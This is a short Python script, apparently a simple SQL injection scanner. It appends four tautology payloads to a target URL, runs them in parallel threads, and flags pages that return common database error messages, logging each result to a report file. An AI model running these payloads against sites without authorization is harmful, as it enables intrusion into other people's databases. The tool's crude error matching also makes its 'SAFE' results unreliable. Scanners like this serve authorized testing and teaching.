import requests
import threading
import time

# Target URL(Enter url here)
target_url = ""  

# Delay between requests
delay = 1

# SQL payloads
payloads = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "' OR 'a'='a",
    "\" OR \"1\"=\"1"
]

# Common SQL error messages
sql_errors = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "sqlstate",
    "syntax error"
]

# Function to test each payload
def test_payload(payload):
    url = target_url + payload
    print("Testing:", payload)

    try:
        response = requests.get(url, timeout=5)
        page = response.text.lower()

        vulnerable = False

        for error in sql_errors:
            if error in page:
                vulnerable = True
                break

        if vulnerable:
            result = "[VULNERABLE] " + payload
        else:
            result = "[SAFE] " + payload

        print(result)

        # Save result to file
        with open("scan_report.txt", "a") as file:
            file.write(result + "\n")

    except:
        print("[ERROR] Could not connect")

    time.sleep(delay)


# Main program
print("Starting SQL Injection Scanner...\n")

threads = []

for payload in payloads:
    t = threading.Thread(target=test_payload, args=(payload,))
    threads.append(t)
    t.start()

for t in threads:
    t.join()

print("\nScan Completed.")
